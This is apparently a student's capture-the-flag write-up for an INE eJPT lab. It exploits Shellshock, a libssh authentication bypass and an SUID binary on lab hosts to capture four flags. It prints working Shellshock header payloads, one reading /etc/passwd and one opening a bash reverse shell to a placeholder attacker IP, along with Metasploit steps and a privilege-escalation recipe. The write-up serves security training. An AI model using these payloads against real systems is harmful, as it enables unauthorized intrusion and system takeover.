# INE eJPT – Host & Network Penetration Testing

## System/Host-Based Attacks – CTF 2

**Author:** hero  
**Platform:** INE  
**Certification Path:** eJPT  
**Category:** Host & Network Penetration Testing  
**Module:** System/Host-Based Attacks  
**Lab:** CTF 2  
**Difficulty:** Practical Lab

---

## Table of Contents

1. Overview
2. Flag 1 – Shellshock Vulnerability Exploitation
3. Flag 2 – Hidden File Enumeration
4. Flag 3 – libssh Authentication Bypass
5. Flag 4 – Privilege Escalation Through an SUID Binary
6. Tools Used
7. Key Takeaways
8. Assessment Results

---

## 1. Overview

This lab focused on identifying and exploiting host-based vulnerabilities across two target machines:

- `target1.ine.local`
- `target2.ine.local`

The assessment involved exploiting a vulnerable CGI application through Shellshock, enumerating hidden files, bypassing SSH authentication through a vulnerable libssh implementation, and investigating a privilege escalation path involving a root-owned SUID executable.

The objective was to capture four flags while applying practical penetration testing methodologies.

---

## 2. Flag 1 – Shellshock Vulnerability Exploitation

**Target:** `target1.ine.local`

### Hint

> Check the root ('/') directory for a file that might hold the key to the first flag.

The hint suggested that the first flag was located in the root directory of the target machine. Therefore, I needed to obtain command execution on the server before accessing the file.

### Methodology

#### Step 1 – Initial Port Scanning

I started with a basic Nmap scan to identify the exposed services.

```bash
nmap -F -T4 -sV target1.ine.local
```

The scan revealed only one open port:

- Port 80 – HTTP

#### Step 2 – Web Application Enumeration

I accessed the target through the browser:

```text
http://target1.ine.local
```

There was no obvious information on the page. However, I noticed that the application redirected the browser to:

```text
/browser.cgi
```

This indicated that the web server was using a CGI application, so I decided to investigate whether it was vulnerable to Shellshock.

#### Step 3 – Detecting the Shellshock Vulnerability

I used Nmap's HTTP Shellshock detection script:

```bash
nmap --script=http-shellshock \
--script-args="http-shellshock.uri=/browser.cgi" \
target1.ine.local
```

The scan reported that the CGI endpoint was vulnerable to Shellshock.
<img width="1209" height="607" alt="shellshock" src="https://github.com/user-attachments/assets/c996519a-d930-4fc3-bb3a-9888300db32f" />

#### Understanding Shellshock (CVE-2014-6271)

Shellshock is a vulnerability in GNU Bash that allows an attacker to execute arbitrary commands when Bash processes specially crafted environment variables containing function definitions.

The vulnerability exists because affected Bash versions did not correctly stop parsing after importing an exported function definition.

Normally, Bash supports exporting functions through environment variables so that other Bash processes can import and use them.

However, vulnerable versions continued interpreting additional commands appended after the function definition.

A simplified example of the malicious function structure is:

```bash
() { :; }; echo "Command executed"
```

The function definition ends before the additional command. In vulnerable Bash versions, the command following the function definition could be executed during environment processing.

#### Why CGI Applications Were Affected

CGI applications commonly translate HTTP request headers into environment variables before executing the CGI script.

For example, an HTTP header such as:

```http
User-Agent: Mozilla/5.0
```

could become an environment variable similar to:

```bash
HTTP_USER_AGENT="Mozilla/5.0"
```

If the CGI application passed this environment variable to a vulnerable Bash process, the malicious function definition could trigger arbitrary command execution.

This is why modifying the `User-Agent` header through Burp Suite could lead to command execution on the target server.

#### Step 4 – Confirming Command Execution

I launched Burp Suite and enabled FoxyProxy to intercept the browser request.

I then sent the request to Burp Repeater and modified the `User-Agent` header.

I replaced its original value with the following payload:

```bash
() { :; }; echo; echo; /bin/bash -c 'cat /etc/passwd'
```

After sending the request, the server returned the contents of `/etc/passwd`.

This confirmed that the target was executing attacker-controlled commands through the vulnerable CGI endpoint.

#### Step 5 – Obtaining a Reverse Shell

After confirming command execution, I attempted to establish an interactive reverse shell.

First, I started a Netcat listener on my attacking machine:

```bash
nc -nvlp 1234
```

Then, I modified the `User-Agent` header again using the following payload:

```bash
() { :; }; echo; echo; /bin/bash -c 'bash -i >& /dev/tcp/INE-IP/1234 0>&1'
```

I replaced `INE-IP` with the IP address of my attacking machine.

After sending the request, the target executed the payload and connected back to my Netcat listener.

I successfully obtained a shell on the target.

#### Step 6 – Retrieving Flag 1

After obtaining shell access, I navigated to the root directory:

```bash
cd /
cat flag.txt
```

The first flag was successfully retrieved.
<img width="1258" height="682" alt="flag1" src="https://github.com/user-attachments/assets/2ca173e5-bdb2-41d6-bc04-e6903b3e3f1d" />

**FLAG 1 – CAPTURED**

---

## 3. Flag 2 – Hidden File Enumeration

**Target:** `target1.ine.local`

### Hint

> In the server root directory, there might be something hidden. Explore `/opt/apache/htdocs/` carefully to find the next flag.

### Methodology

Since I already had an active shell from the previous exploitation step, I continued enumerating the target's web server directory.

I navigated to the specified directory:

```bash
cd /opt/apache/htdocs
```

Next, I listed all files, including hidden ones:

```bash
ls -la
```

The output revealed a hidden file named:

```text
.flag.txt
```

I accessed its contents:

```bash
cat .flag.txt
```

The second flag was successfully retrieved.

**Why `ls -la`?**

The `-a` option displays hidden files, including filenames that begin with a dot (`.`).

The `-l` option provides detailed file information, such as ownership, permissions, file size, and modification time.

<img width="1234" height="647" alt="flag2" src="https://github.com/user-attachments/assets/4687b781-ff4d-4851-8a31-796073a91e3b" />

**FLAG 2 – CAPTURED**

---

## 4. Flag 3 – libssh Authentication Bypass

**Target:** `target2.ine.local`

### Hint

> Investigate the users' home directory and consider using `libssh_auth_bypass` to uncover the flag.

The hint explicitly pointed toward an authentication bypass vulnerability in libssh.

### Methodology

#### Step 1 – Initial Port Scanning

I started by scanning the second target:

```bash
nmap -F -T4 -sV target2.ine.local
```

The scan revealed an SSH service running an affected libssh version:

```text
libssh 0.8.3
```

#### Step 2 – Vulnerability Research

I searched for known vulnerabilities affecting the identified version:

```bash
searchsploit libssh
```

The search results revealed an authentication bypass vulnerability and references to a Metasploit module.

#### Understanding the libssh Authentication Bypass

The vulnerability is commonly identified as **CVE-2018-10933**.

It affects vulnerable versions of libssh when operating in server mode.

During the SSH authentication process, the server expects a client authentication request:

```text
SSH2_MSG_USERAUTH_REQUEST
```

However, the vulnerable implementation incorrectly accepts an unexpected:

```text
SSH2_MSG_USERAUTH_SUCCESS
```

message from the client.

Instead of rejecting the unexpected message, the vulnerable state machine treats the session as authenticated.

As a result, an unauthenticated attacker may bypass the normal authentication process and obtain access to the SSH session without providing valid credentials.

The important point is that this vulnerability is not a password brute-force attack. It is a flaw in the SSH protocol message handling within the affected libssh implementation.

#### Step 3 – Exploiting the Vulnerability with Metasploit

I launched the Metasploit Framework:

```bash
msfconsole
```

Then, I searched for the relevant module:

```text
search lib_ssh
```

After identifying the authentication bypass module, I selected it and reviewed its available options:

```text
show options
```

I configured the target:

```text
set RHOSTS target2.ine.local
```

I also enabled pseudo-terminal spawning:

```text
set SPAWN_PTY true
```

Finally, I executed the module:

```text
run
```

The exploit completed successfully and provided shell access without requiring valid SSH credentials.

#### Step 4 – Retrieving Flag 3

After obtaining the shell, I navigated to the users' home directory:

```bash
cd /home/users
```

I accessed the flag:

```bash
cat flag.txt
```

The third flag was successfully retrieved.

<img width="1245" height="701" alt="flag3" src="https://github.com/user-attachments/assets/2bac899e-811b-429e-b880-d9e0f99609b3" />

**FLAG 3 – CAPTURED**

---

## 5. Flag 4 – Privilege Escalation Through an SUID Binary

**Target:** `target2.ine.local`

### Hint

> The most restricted areas often hold the most valuable secrets. Look into the `/root` directory to find the hidden flag.

The hint suggested that the final flag was inside `/root`, which normally requires root privileges.

Since I already had a shell as a non-root user, I needed to investigate the system for a possible privilege escalation path.

### Methodology

#### Step 1 – Enumerating the Users' Home Directory

I started by inspecting the current directory:

```bash
cd /home/users
ls -la
```

The directory contained two interesting files:

```text
welcome
greetings
```

Both files were owned by root.

The `welcome` file had the SUID permission enabled, while `greetings` had restricted permissions.

This was particularly interesting because the SUID bit allows an executable to run with the effective user ID of its owner rather than the user who launched it.

Since `welcome` was owned by root and had the SUID bit enabled, executing it could provide access to root-level privileges, depending on how the binary handled its execution.

#### Step 2 – Identifying the File Type

I used the `file` command to identify the type of `welcome`:

```bash
file welcome
```

The output identified it as a binary executable.

The `file` command examines a file's contents and metadata to determine its format and type.

#### Step 3 – Inspecting the Binary Strings

Next, I used the `strings` utility:

```bash
strings welcome
```

This command extracts readable character sequences from binary files.

While reviewing the output, I noticed a reference to:

```text
greetings
```

This suggested that the `welcome` executable was attempting to execute or interact with another file named `greetings`.

This was an important discovery because I had control over the directory in which both files were located.

#### Step 4 – Understanding the Privilege Escalation Vulnerability

The privilege escalation opportunity resulted from the combination of two important conditions:

1. The `welcome` executable was owned by root and had the SUID bit enabled and with permission to read-execute for users r-x
2. The current user had sufficient permissions on `/home/users` to remove and create directory entries.

The second condition is important because Linux file deletion and replacement permissions are primarily controlled by the parent directory's permissions, not simply by the permissions of the file itself.

The executable referenced a file named `greetings`. Since I could manipulate directory entries in the current directory, I could replace the original file with another executable while keeping the same filename.

If the SUID executable launched this replacement file in a privileged execution context, the replacement could be used to obtain elevated access.

#### Step 5 – Replacing the Referenced File

I first removed the original `greetings` file:

```bash
rm greetings
```

When prompted for confirmation, I entered:

```text
y
```

Next, I copied Bash into a new file with the same name:

```bash
cp /bin/bash greetings
```

I then ensured that the new file was executable:

```bash
chmod +x greetings
```

Finally, I executed the original SUID binary:

```bash
./welcome
```

The binary executed the replacement file, and I successfully obtained an elevated shell.

This demonstrated how an SUID executable that references a file in a user-writable directory can introduce a privilege escalation vulnerability.

<img width="1264" height="662" alt="root" src="https://github.com/user-attachments/assets/d5dc3f3f-dbf7-4b41-984f-065c991d667e" />

#### Step 6 – Retrieving Flag 4

After obtaining root access, I navigated to the root directory:

```bash
cd /root
```

Then, I retrieved the final flag:

```bash
cat flag.txt
```

The fourth flag was successfully retrieved.

<img width="1246" height="654" alt="flag4" src="https://github.com/user-attachments/assets/2f962dbb-26c4-4869-9e17-105efb4d7f00" />

**FLAG 4 – CAPTURED**

---

## 6. Tools Used

| Tool | Purpose |
|---|---|
| Nmap | Port scanning, service detection, and Shellshock vulnerability detection |
| Burp Suite | Intercepting and modifying HTTP requests |
| FoxyProxy | Routing browser traffic through Burp Suite |
| Netcat | Establishing a reverse shell listener |
| Searchsploit | Identifying known vulnerabilities and exploits |
| Metasploit | Exploiting the libssh authentication bypass |
| Linux CLI | File enumeration, navigation, and flag retrieval |
| file | Identifying executable file types |
| strings | Extracting readable strings from binary files |
| cp / rm / chmod | File manipulation and permission changes |

---

## 7. Key Takeaways

1. **Shellshock:** Learned how vulnerable Bash versions process exported function definitions and how CGI applications can expose this vulnerability through HTTP request headers.

2. **HTTP Header Exploitation:** Understood how an attacker can manipulate the `User-Agent` header to trigger command execution in a vulnerable CGI environment.

3. **Post-Exploitation:** Practiced moving from command execution to an interactive reverse shell.

4. **Linux File Enumeration:** Learned the importance of checking hidden files using `ls -la`, especially when investigating directories specified by hints.

5. **libssh Authentication Bypass:** Understood how incorrect SSH protocol message handling can allow authentication bypass without valid credentials.

6. **Binary Enumeration:** Used `file` and `strings` to inspect an executable and identify potentially interesting file references.

7. **SUID Privilege Escalation:** Learned how SUID permissions can cause an executable to run with its owner's effective privileges.

8. **Insecure File References:** Understood how a privileged executable referencing a file in a user-writable directory can create a privilege escalation opportunity when the referenced file can be replaced.

---

## 8. Assessment Results

| Task | Target | Technique | Result |
|---|---|---|---|
| Flag 1 | target1.ine.local | Shellshock (CVE-2014-6271) | Captured |
| Flag 2 | target1.ine.local | Hidden File Enumeration | Captured |
| Flag 3 | target2.ine.local | libssh Authentication Bypass (CVE-2018-10933) | Captured |
| Flag 4 | target2.ine.local | SUID Privilege Escalation | Captured |

**4 / 4 FLAGS CAPTURED – LAB COMPLETED**

**Author: hero**
